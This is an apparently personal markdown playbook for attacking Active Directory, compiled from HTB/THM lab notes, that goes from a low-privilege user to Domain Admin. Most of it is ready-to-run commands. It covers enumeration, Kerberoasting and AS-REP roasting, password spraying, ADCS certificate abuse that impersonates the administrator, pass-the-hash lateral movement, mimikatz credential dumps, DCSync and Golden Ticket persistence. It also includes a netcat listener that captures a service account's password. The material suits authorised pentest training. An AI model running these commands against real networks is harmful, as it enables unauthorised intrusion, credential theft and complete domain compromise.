# Active Directory — Methodology

> My working playbook for going from a single low-privileged foothold to Domain
> Admin. Built from notes across AD-focused HTB / THM / Proving Grounds machines.

**The mindset that matters:** think in **chains, not boxes**. Starting from one
low-priv user, the goal is a path to the Domain Controller — so the flow is
always: enumerate → **BloodHound** → find a Kerberos/ACL/ADCS path → move
laterally → collect credentials on each host → reach the DC.

Hashcat modes I reach for constantly: NTLM `1000` · Kerberoast (TGS) `13100` ·
AS-REP `18200` · NetNTLMv2 `5600`.

Related: [Initial Enumeration](./enumeration.md) · [Windows PrivEsc](./windows-privesc.md) · [Linux PrivEsc](./linux-privesc.md)

---

## Phase 0 — Enumerate the domain (with whatever creds you have)

```bash
nxc smb <DC_IP>                                   # hostname, domain, signing
nxc smb <DC_IP> -u user -p 'pass' --users --groups --shares --pass-pol
nxc ldap <DC_IP> -u user -p 'pass' --bloodhound -c all --dns-server <DC_IP>
enum4linux-ng -A -u user -p pass <DC_IP>
ldapsearch -x -H ldap://<DC_IP> -D 'user@domain' -w pass -b 'DC=domain,DC=local'
```

> **Run `--pass-pol` first.** Know the lockout threshold *before* you spray anything.
> A single account lockout can burn hours (or, in an exam, the box).

**BloodHound collection** — this is the map the whole engagement runs on:
```bash
bloodhound-python -u user -p 'pass' -d domain.local -ns <DC_IP> -c all
# or on Windows: SharpHound.exe -c All
```
Import the data, **Mark as Owned** everything I control, then run *Shortest Path
to Domain Admins* and *Shortest Path from Owned Principals*.

---

## Phase 0.5 — Credential sources beyond the obvious

**Exposed automation code on a share (Ansible/Terraform/Puppet/etc.):**
secret-encryption in these tools only protects the *value*, not the fact
that a variable exists and where it's consumed. Pull the whole tree and
grep for anything password-shaped, including vendor-specific secret
formats:
```bash
smbclient //<IP>/'ShareName' -N -c "prompt OFF; recurse ON; mget *"
grep -rEi "pass(word)?|secret|vault" .
```
**Ansible Vault specifically:** a `!vault |` block in a YAML file keeps
its original indentation when copy-pasted out — strip it before any vault
tool will touch it, keeping the `$ANSIBLE_VAULT;...` header and the hex on
separate lines:
```bash
sed -i 's/^[[:space:]]*//' vaultblock.txt
ansible2john vaultblock.txt > vaultblock.hash
john --wordlist=rockyou.txt vaultblock.hash        # cracks the Vault password
ansible-vault decrypt vaultblock.txt                # → the real plaintext secret
```
A cracked Vault password is shared by every block from the same source
file — crack it once, decrypt everything else from that file with it.

**An app that lets you edit its own backend connection settings (LDAP,
SMTP, webhook URL, etc.) is an SSRF-adjacent credential-capture primitive:**
repoint the setting at a listener you control, then trigger the app's own
"test connection" button — it will often hand you its service account's
password in the clear.
```bash
nc -lvnp 389        # or whatever protocol the backend speaks
# then trigger the app's "test connection" against <attacker_ip>:<port>
```

## Phase 1 — No credentials yet (network access only)

```bash
nxc smb <TARGET_IP> -u '' -p ''                          # null session
nxc smb <TARGET_IP> -u guest -p '' --rid-brute           # RID cycling → user list
impacket-GetNPUsers domain/ -usersfile users.txt -no-pass -dc-ip <DC_IP>   # AS-REP roasting
# responder -I <iface>  → capture/relay NetNTLMv2 (only if in scope)
```

## Phase 2 — Have a user → Kerberos

```bash
impacket-GetUserSPNs domain/user:pass -dc-ip <DC_IP> -request     # Kerberoast (hashcat -m 13100)
impacket-GetNPUsers  domain/user:pass -dc-ip <DC_IP> -request     # AS-REP    (hashcat -m 18200)
nxc smb <DC_IP> -u users.txt -p '<PASSWORD>' --continue-on-success   # spray — respect the lockout policy
```

---

## Phase 3 — Escalation paths (BloodHound tells you which apply)

**ACL abuse:**
- **GenericAll / GenericWrite** on a user → targeted Kerberoast or shadow credentials.
- **ForceChangePassword** → reset the victim's password.
- **WriteDACL / WriteOwner** → grant yourself rights, then use one of the above.
- **AddMember** → add yourself to a group.
- **Shadow credentials:** `certipy shadow auto -u user@domain -p pass -account victim`

**ADCS (vulnerable certificate templates):**
```bash
certipy find -vulnerable -u user@domain -p pass -dc-ip <DC_IP>
certipy req  -u user@domain -p pass -ca <CA> -template <VulnTemplate> -upn administrator@domain
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>    # → NT hash / TGT
```

> **Enrollment restricted to `Domain Computers`, not `Authenticated Users`?**
> Check `ms-DS-MachineAccountQuota` (default 10) — any domain user can add a
> computer account, which lands in `Domain Computers` automatically and then
> satisfies the template's enrollment rights:
> ```bash
> impacket-addcomputer -computer-name 'EVILPC$' -computer-pass 'Pass123!' -dc-ip <DC_IP> domain/user:pass
> certipy req -u 'EVILPC$' -p 'Pass123!' -dc-ip <DC_IP> -ca <CA> -template <VulnTemplate> -upn administrator@domain
> ```

> **PKINIT fails with `KDC_ERR_PADATA_TYPE_NOSUPP`?** Don't keep retrying
> Kerberos — fall back to **Pass-the-Cert**, which authenticates the same
> certificate over LDAPS/Schannel (TLS client-cert auth) instead of Kerberos.
> Certipy has this built in, and it drops into an LDAP shell that can reset a
> password directly rather than just handing back an NT hash:
> ```bash
> certipy auth -pfx administrator.pfx -dc-ip <DC_IP> -ldap-shell
> # inside the shell:
> change_password administrator 'NewPassword123!'
> ```
> (The standalone [PassTheCert](https://github.com/AlmondOffSec/PassTheCert)
> tool does the same thing if certipy's built-in shell isn't an option. See
> [certipy issue #64](https://github.com/ly4k/Certipy/issues/64) for other
> cases this shows up in, e.g. DC certs with ESC8 but no usable PKINIT path.)

**Delegation:** unconstrained (dump TGTs) · constrained (`getST -impersonate`) ·
RBCD (write `msDS-AllowedToActOnBehalfOfOtherIdentity`).

**High-value groups:**
- **Backup Operators / SeBackup** → dump NTDS/SAM (Phase 6).
- **Server Operators** → change a service binpath on the DC → SYSTEM.
- **DnsAdmins** → `dnscmd` DLL injection → SYSTEM on the DC.
- **Account Operators** → manage non-protected accounts.

---

## Phase 4 — Lateral movement

```bash
evil-winrm -i <TARGET_IP> -u user -p pass
evil-winrm -i <TARGET_IP> -u user -H <NTLM>                    # pass-the-hash
impacket-psexec/wmiexec/smbexec domain/user@<TARGET_IP> -hashes :<NTLM>
# overpass-the-hash / pass-the-ticket
impacket-getTGT domain/user -hashes :<NTLM>
export KRB5CCNAME=user.ccache ; impacket-psexec -k -no-pass domain/user@<host>
# Windows: runas /netonly /user:domain\user cmd
```

## Phase 5 — Credential access on each host
```
mimikatz # privilege::debug ; sekurlsa::logonpasswords ; lsadump::sam ; lsadump::dcsync /user:krbtgt
```
```bash
reg save hklm\sam sam & reg save hklm\system system   # → secretsdump LOCAL
```
Also worth collecting: LSASS dumps, DPAPI secrets, cached credentials, **GMSA**, and **LAPS** (`ms-Mcs-AdmPwd`).

## Phase 6 — Domain dominance
```bash
impacket-secretsdump -just-dc domain/user:pass@<DC_IP>          # DCSync
impacket-secretsdump -ntds ntds.dit -system system LOCAL        # Backup Operators route
# Golden Ticket from the krbtgt hash — persistence
```

---

## Tools
NetExec (`nxc`) · BloodHound · Impacket (GetUserSPNs / GetNPUsers / secretsdump /
psexec / getST / getTGT) · `certipy` · `evil-winrm` · `mimikatz` · `Rubeus` · `hashcat`

---

## My six golden rules

1. **BloodHound first** — never guess a path; mark Owned as you go.
2. `--pass-pol` before any spray.
3. One user → target the DC. Chains, not boxes.
4. Kerberoast + AS-REP roasting are the first move after getting any user.
5. On every host: dump credentials and reuse them (PtH/PtT/spray) to reach the next.
6. Log every hash, password, and ticket — messy notes cost time and access.

---

## References

- [The Hacker Recipes](https://www.thehacker.recipes/)
- [HackTricks — Active Directory Methodology](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- [BloodHound docs](https://bloodhound.readthedocs.io)
